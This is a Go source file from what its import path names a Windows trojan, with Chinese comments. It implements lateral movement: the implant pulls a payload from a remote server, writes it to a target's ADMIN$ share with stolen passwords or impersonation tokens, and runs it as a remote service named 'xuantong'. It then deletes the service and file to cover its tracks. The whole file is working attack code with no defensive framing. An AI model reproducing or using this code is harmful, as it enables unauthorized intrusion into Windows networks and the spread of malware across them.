package core

import (
	"bytes"
	crand "crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"os"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"

	"trojan_for_windows/tools"
)

// 横向投递（0xB8）的 psexec 技术：ADMIN$ 会话 → 写载荷 → SCM 服务创建/
// 启动/删除 → 回滚与清理。全程可走令牌线程（cred=token: 时用当前模拟身份）。

var (
	lateralExecMu   sync.Mutex
	lateralExecBusy = map[string]bool{}
)

// lateralExecMaxBinary 是一次投递拉取的叶子载荷上限（128 MiB）。
const lateralExecMaxBinary = 128 * 1024 * 1024

// lateralServiceName 是 psexec 投递创建的服务名，也是载荷侧
// StartServiceCtrlDispatcher 分发器表里的服务名（见 core/service.go）。
//
// SCM 用服务名把「它启动的进程」和分发器表里的服务项对上：表里填 nil 或
// 别的名字时，SCM 判成 1063 ERROR_FAILED_SERVICE_CONTROLLER_CONNECT，
// StartService 回 1053 并终止进程（Windows 实机验证发现）。因此投递侧与
// 载荷侧必须用同一个常量；这里放在两棵 Windows 树共享的文件里。
const lateralServiceName = "xuantong"

var (
	mprDLL                     = windows.NewLazySystemDLL("mpr.dll")
	procWNetAddConnection2W    = mprDLL.NewProc("WNetAddConnection2W")
	procWNetCancelConnection2W = mprDLL.NewProc("WNetCancelConnection2W")
)

type netResource struct {
	Scope       uint32
	Type        uint32
	DisplayType uint32
	Usage       uint32
	LocalName   *uint16
	RemoteName  *uint16
	Comment     *uint16
	Provider    *uint16
}

const resourcetypeDisk = 1

// LateralExec 处理 0xB8：拉取叶子载荷并按 psexec 技术投递到目标执行。
//
// 内容：xtle1|<technique>|<target>|<cred>|<dp_addr>|<pull_route>|<pull_credential>|
// <filename>|<sha256>|<remote_name>|<cleanup>|<link_id>|<extra>
// cred 为 pw:<b64(user)>:<b64(pass)> 或 token:（当前模拟令牌，要求先 0xB9）。
// 结果多行回报步骤、落点与服务名，绝不回显口令与凭据。
func LateralExec(newkey, taskType string, taskTime int64, content string) {
	parts := strings.Split(content, "|")
	if len(parts) < 13 || parts[0] != "xtle1" {
		TaskRetInfo(newkey, "横向投递任务参数错误", taskTime)
		return
	}
	technique, target, cred := parts[1], parts[2], parts[3]
	dpAddr, pullRoute, pullCred := parts[4], parts[5], parts[6]
	wantSha, remoteName, cleanup, linkID := parts[8], parts[9], parts[10], parts[11]
	if technique != "psexec" {
		TaskRetInfo(newkey, "本平台仅支持 psexec 投递技术："+technique, taskTime)
		return
	}
	if target == "" || strings.ContainsAny(target, " \t\r\n") {
		TaskRetInfo(newkey, "横向投递目标非法", taskTime)
		return
	}
	switch cleanup {
	case "", "full", "service", "none":
	default:
		TaskRetInfo(newkey, "横向投递 cleanup 非法："+cleanup, taskTime)
		return
	}
	useToken := cred == "token:"
	var user, pass string
	if !useToken {
		u, p, err := lateralExecCred(cred)
		if err != nil {
			TaskRetInfo(newkey, "横向投递凭据解析失败："+err.Error(), taskTime)
			return
		}
		user, pass = u, p
	} else if !TokenActive() {
		TaskRetInfo(newkey, "当前无模拟令牌（先执行 0xB9 steal/make）", taskTime)
		return
	}
	if remoteName == "" {
		remoteName = randomHexName(8)
	}

	lateralExecMu.Lock()
	if lateralExecBusy[linkID] {
		lateralExecMu.Unlock()
		TaskRetInfo(newkey, "投递任务已在运行", taskTime)
		return
	}
	lateralExecBusy[linkID] = true
	lateralExecMu.Unlock()
	defer func() {
		lateralExecMu.Lock()
		delete(lateralExecBusy, linkID)
		lateralExecMu.Unlock()
	}()

	var steps []string
	credLabel := "口令"
	if useToken {
		credLabel = "模拟令牌"
	}
	steps = append(steps, fmt.Sprintf("横向投递(psexec)开始：目标 %s 链路 %s（%s认证）", target, linkID, credLabel))

	data, err := lateralExecPull(dpAddr, pullRoute, pullCred, wantSha)
	if err != nil {
		TaskRetInfo(newkey, strings.Join(append(steps, "拉取叶子载荷失败："+err.Error()), "\n"), taskTime)
		return
	}
	steps = append(steps, fmt.Sprintf("叶子载荷已校验：%d 字节", len(data)))

	remoteExe := remoteName + ".exe"
	// 服务名必须是载荷编译期已知的常量：SCM 用服务名把启动的进程和
	// StartServiceCtrlDispatcher 的分发器表对上（见 core/service.go）。
	svcName := lateralServiceName
	run := func(fn func() ([]string, error)) ([]string, error) {
		if useToken {
			var msg []string
			err := runAsToken(func() error {
				var e error
				msg, e = fn()
				return e
			}, 240*time.Second)
			return msg, err
		}
		return fn()
	}
	tail, err := run(func() ([]string, error) { return psexecDeliver(target, user, pass, data, remoteExe, svcName, cleanup) })
	if err != nil {
		steps = append(steps, "投递失败："+err.Error())
		steps = append(steps, tail...)
		TaskRetInfo(newkey, strings.Join(steps, "\n"), taskTime)
		return
	}
	steps = append(steps, tail...)
	steps = append(steps, "链路 "+linkID+" 待启动（0xB6）")
	TaskRetInfo(newkey, strings.Join(steps, "\n"), taskTime)
}

// lateralExecCred 解析 pw:<b64(user)>:<b64(pass)> 形态的凭据段。
func lateralExecCred(cred string) (string, string, error) {
	if !strings.HasPrefix(cred, "pw:") {
		return "", "", fmt.Errorf("不支持凭据形态")
	}
	userB64, passB64, ok := strings.Cut(cred[3:], ":")
	if !ok {
		return "", "", fmt.Errorf("凭据段格式错误")
	}
	user, err := base64.StdEncoding.DecodeString(userB64)
	if err != nil || len(user) == 0 {
		return "", "", fmt.Errorf("用户名解码失败")
	}
	pass, err := base64.StdEncoding.DecodeString(passB64)
	if err != nil || len(pass) == 0 {
		return "", "", fmt.Errorf("口令解码失败")
	}
	return string(user), string(pass), nil
}

// randomHexName 生成密码学随机 hex 名（目标侧文件/服务名）。
func randomHexName(n int) string {
	b := make([]byte, (n+1)/2)
	if _, err := crand.Read(b); err != nil {
		return fmt.Sprintf("x%d", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)[:n]
}

// lateralExecPull 按 0xB8 约定把 temp 桶里的叶子载荷拉到内存：凭据握手 →
// 分段拉取 → SHA256 校验（上限 128 MiB）。
//
// temp 桶里的横向叶子与 trojan 桶是同一份二进制字节（不是 0xB4 shellcode 的
// hex 文本），因此这里按原始字节拼接并直接对收到的字节做摘要校验。
func lateralExecPull(dpAddr, route, credential, wantSha string) ([]byte, error) {
	client, err := newFSClient(fsTransportHTTP, resourceAddr(dpAddr), route)
	if err != nil {
		return nil, err
	}
	defer client.close()
	if err := client.handshake(credential, tools.FSOpPull); err != nil {
		return nil, err
	}
	total := client.totalSize()
	var out bytes.Buffer
	hasher := sha256.New()
	received := int64(0)
	err = client.pullStream(total, func(offset int64, data []byte) error {
		hasher.Write(data)
		received += int64(len(data))
		if int64(out.Len())+int64(len(data)) > lateralExecMaxBinary {
			return fmt.Errorf("载荷超过上限")
		}
		_, werr := out.Write(data)
		return werr
	})
	if err != nil {
		return nil, err
	}
	if total > 0 && received != total {
		return nil, fmt.Errorf("载荷长度不一致")
	}
	if wantSha == "" || !strings.EqualFold(hex.EncodeToString(hasher.Sum(nil)), wantSha) {
		return nil, fmt.Errorf("载荷摘要不匹配")
	}
	return out.Bytes(), nil
}

// psexecDeliver 执行 psexec 序列并返回步骤日志；任一步失败逐级回滚。
// 远端落点：ADMIN$（%SystemRoot%）；服务启动后立即标记删除。
func psexecDeliver(target, user, pass string, data []byte, remoteExe, svcName, cleanup string) ([]string, error) {
	var steps []string
	share := `\\` + target + `\ADMIN$`
	remotePath := share + `\` + remoteExe
	binPath := `%SystemRoot%\` + remoteExe

	if err := wnetAddConnection(share, user, pass); err != nil {
		return steps, fmt.Errorf("建立 %s 会话失败：%v（检查凭据与 445 可达）", share, err)
	}
	defer wnetCancelConnection(share)
	steps = append(steps, "已建立 ADMIN$ 会话")

	if err := os.WriteFile(remotePath, data, 0644); err != nil {
		return steps, fmt.Errorf("写入载荷 %s 失败：%v", remotePath, err)
	}
	steps = append(steps, "已写入载荷："+remotePath)

	mgr, err := windows.OpenSCManager(windows.StringToUTF16Ptr(target), nil, windows.SC_MANAGER_CREATE_SERVICE)
	if err != nil {
		rollbackFile(remotePath, &steps, cleanup)
		return steps, fmt.Errorf("打开目标服务管理器失败：%v", err)
	}
	defer windows.CloseServiceHandle(mgr)

	// 上一次投递可能留下同名服务（DeleteService 后要等进程退出才真正消失，
	// 期间重建会回 1073「marked for deletion」）。这里先尽力删一次。
	if old, oerr := windows.OpenService(mgr, windows.StringToUTF16Ptr(svcName), windows.SERVICE_ALL_ACCESS); oerr == nil {
		_ = windows.DeleteService(old)
		_ = windows.CloseServiceHandle(old)
	}

	svc, usedName, err := createServiceWithFallback(mgr, svcName, binPath)
	if err != nil {
		rollbackFile(remotePath, &steps, cleanup)
		return steps, fmt.Errorf("创建服务 %s 失败：%v", svcName, err)
	}
	if usedName != svcName {
		steps = append(steps, "同名服务待删除，已改用服务名："+usedName)
	}
	svcName = usedName
	steps = append(steps, "已创建服务："+svcName+"（binpath "+binPath+"）")

	if err := windows.StartService(svc, 0, nil); err != nil {
		_ = windows.DeleteService(svc)
		rollbackFile(remotePath, &steps, cleanup)
		return steps, fmt.Errorf("启动服务失败：%v", err)
	}
	steps = append(steps, "服务已启动")

	if cleanup != "none" {
		if err := windows.DeleteService(svc); err != nil {
			steps = append(steps, "服务删除标记失败（需手工清理）："+fmt.Sprint(err))
		} else {
			steps = append(steps, "服务已标记删除")
		}
	}
	switch cleanup {
	case "", "full":
		// 运行中的 exe 被映像锁锁定：尽力删除，失败如实回报。
		if err := os.Remove(remotePath); err != nil {
			steps = append(steps, "载荷文件清理：尽力删除失败（映像锁，运行期常态）——"+remotePath)
		} else {
			steps = append(steps, "载荷文件已删除："+remotePath)
		}
	case "service":
		steps = append(steps, "载荷文件保留："+remotePath)
	}
	return steps, nil
}

// createServiceWithFallback 创建服务；同名服务被标记删除（1072）时换一个
// 随机后缀名重试。
//
// DeleteService 只是打删除标记：服务进程退出前 SCM 仍占着名字，短时间内
// 重投同一个服务名会一直回 1072。旧实现就此失败，连续测试/二次投递必须
// 人工等或手工清服务；换名重试对调用方无感，且清理逻辑用的是返回的实际名。
func createServiceWithFallback(mgr windows.Handle, name, binPath string) (windows.Handle, string, error) {
	candidate := name
	for attempt := 0; attempt < 4; attempt++ {
		svc, err := windows.CreateService(mgr,
			windows.StringToUTF16Ptr(candidate), windows.StringToUTF16Ptr(candidate),
			windows.SERVICE_ALL_ACCESS, windows.SERVICE_WIN32_OWN_PROCESS,
			windows.SERVICE_DEMAND_START, windows.SERVICE_ERROR_IGNORE,
			windows.StringToUTF16Ptr(binPath), nil, nil, nil, nil, nil)
		if err == nil {
			return svc, candidate, nil
		}
		if !errors.Is(err, windows.ERROR_SERVICE_MARKED_FOR_DELETE) {
			return 0, name, err
		}
		candidate = fmt.Sprintf("%s%04x", name, uint16(randUint32()))
	}
	return 0, name, fmt.Errorf("服务名持续被占用（marked for deletion）")
}

// randUint32 返回一个随机 32 位整数（服务名后缀用，不涉及密码学强度）。
func randUint32() uint32 {
	var b [4]byte
	if _, err := crand.Read(b[:]); err != nil {
		return uint32(time.Now().UnixNano())
	}
	return binary.LittleEndian.Uint32(b[:])
}

// rollbackFile 在失败路径上按 cleanup 尽力清理已写入的载荷。
func rollbackFile(remotePath string, steps *[]string, cleanup string) {
	if cleanup == "none" {
		return
	}
	if err := os.Remove(remotePath); err == nil {
		*steps = append(*steps, "回滚：已删除写入的载荷 "+remotePath)
	}
}

// wnetAddConnection 用显式凭据（user/pass 非空）或当前线程令牌建立共享会话。
func wnetAddConnection(share, user, pass string) error {
	res := netResource{Type: resourcetypeDisk, RemoteName: utf16Ptr(share)}
	var u, p uintptr
	if user != "" {
		u = uintptr(unsafe.Pointer(utf16Ptr(user)))
	}
	if pass != "" {
		p = uintptr(unsafe.Pointer(utf16Ptr(pass)))
	}
	r1, _, e1 := syscall.Syscall6(procWNetAddConnection2W.Addr(), 4,
		uintptr(unsafe.Pointer(&res)), p, u, 0, 0, 0)
	if r1 != 0 {
		return winErr(uint32(r1), e1)
	}
	return nil
}

// wnetCancelConnection 断开共享会话（尽力而为）。
func wnetCancelConnection(share string) {
	r1, _, _ := syscall.Syscall6(procWNetCancelConnection2W.Addr(), 3,
		uintptr(unsafe.Pointer(utf16Ptr(share))), 0, 0, 0, 0, 0)
	_ = r1
}

func utf16Ptr(s string) *uint16 {
	p, _ := windows.UTF16PtrFromString(s)
	return p
}

// winErr 把 WNet 返回码转成可读错误（含系统错误文本）。
func winErr(code uint32, e1 error) error {
	if int(code) == int(windows.ERROR_SESSION_CREDENTIAL_CONFLICT) {
		return fmt.Errorf("已有到该目标的会话冲突（%d）：%v", code, e1)
	}
	return fmt.Errorf("WNet 错误 %d：%v", code, e1)
}
